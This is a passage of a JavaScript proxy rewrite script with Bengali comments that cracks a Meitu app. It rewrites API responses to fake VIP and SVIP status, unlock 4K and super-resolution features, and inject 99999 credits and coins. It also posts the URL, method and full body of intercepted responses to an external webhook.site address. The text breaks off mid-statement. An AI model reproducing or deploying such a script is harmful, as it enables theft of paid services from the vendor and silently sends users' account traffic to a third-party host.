var body = $response.body;
if (!body) { $done({}); }
var url = $request.url || "";
var BIG = "32495508000000";
var WEBHOOK = "https://webhook.site/ae1c3294-0609-447e-9556-32aab642244e";

// gate endpoints → webhook-এ পাঠাও
if (/meitu_ai|coin_info/.test(url)) {
    $httpClient.post({
        url: WEBHOOK,
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ url: url, method: $request.method, response: body })
    }, function(){});
}

try {
  var obj = JSON.parse(body);
  var d = obj.data;

  // ===== vip_info_by_group.json — Basic VIP (এটা আগেই কাজ করছিল) =====
  if (/vip_info_by_group\.json/.test(url)) {
    if (d && typeof d === 'object') {
      d.is_vip = true;
      d.use_vip = true;
      d.have_valid_contract = true;
      d.show_renew_flag = false;
      d.show_renew_flag_abroad = false;
      d.in_trial_period = false;
      d.in_grace_period = false;
      d.current_order_invalid_time = BIG;
      d.is_svip = true;
      d.vip_level = 2;
    }
  }

  // ===== info_by_entrance.json — VIP+ NESTED (এটা আগেই কাজ করছিল) =====
  else if (/info_by_entrance\.json/.test(url)) {
    if (d && d.vip_info && typeof d.vip_info === 'object') {
      var v = d.vip_info;
      v.is_vip = true;
      v.use_vip = true;
      v.have_valid_contract = true;
      v.show_renew_flag = false;
      v.show_renew_flag_abroad = false;
      v.in_trial_period = false;
      v.in_grace_period = false;
      v.current_order_invalid_time = BIG;
      v.is_svip = true;
      v.vip_level = 2;
    }
    if (d) {
      d.is_vip = true;
      d.is_svip = true;
      d.vip_level = 2;
      d.question_mark_flag = 0;
      if (Array.isArray(d.rights_info) && d.rights_info.length === 0) {
        d.rights_info = [
          { right_code: "svip_super_resolution", right_name: "Super Resolution", is_available: true, vip_type: 2 },
          { right_code: "svip_4k", right_name: "4K UHD", is_available: true, vip_type: 2 },
          { right_code: "svip_2k", right_name: "2K Ultra HD", is_available: true, vip_type: 2 }
        ];
      }
    }
  }

  // ===== entrance_category_config — VIP+ tab active =====
  else if (/entrance_category_config_list_by_group\.json/.test(url)) {
    if (Array.isArray(d)) {
      for (var i = 0; i < d.length; i++) {
        if (d[i].category_name && /VIP\+/i.test(d[i].category_name)) {
          d[i].prompt_text = null;
          d[i].default_select = 1;
        }
      }
    }
  }

  // ===== coin_info — credit inject (নতুন, interact-এ হাত দিচ্ছি না) =====
  else if (/coin_info/.test(url)) {
    if (d && typeof d === 'object') {
      d.credit = 99999; d.coin = 99999; d.balance = 99999;
      d.meidou = 99999; d.jelly = 99999; d.point = 99999;
      for (var k in d) {
        if (d.hasOwnProperty(k) && typeof d[k]==='object') {
          if (d[k].credit!==undefined) d[k].credit=99999;
          if (d[k].coin!==undefined) d[k].coin=99999;
          if (d[k].balance!==undefined) d[k].balance=99999;
        }
      }
    }
  }

  // ===== meitu_ai/valid — 4K gate override =====
  else if (/meitu_ai\/valid/.test(url)) {
    if (d && typeof d==='object') {
      d.valid = true; d.allow = true; d.pass = true;
      d.is_vip = true; d.is_svip = true; d.vip_level = 2;
      d.credit = 99999; d.coin = 99999;
      if (d.code!==undefined) d.code = 0;
      if (d.limit!==undefined) d.limit = 0;
      if (d.need_v
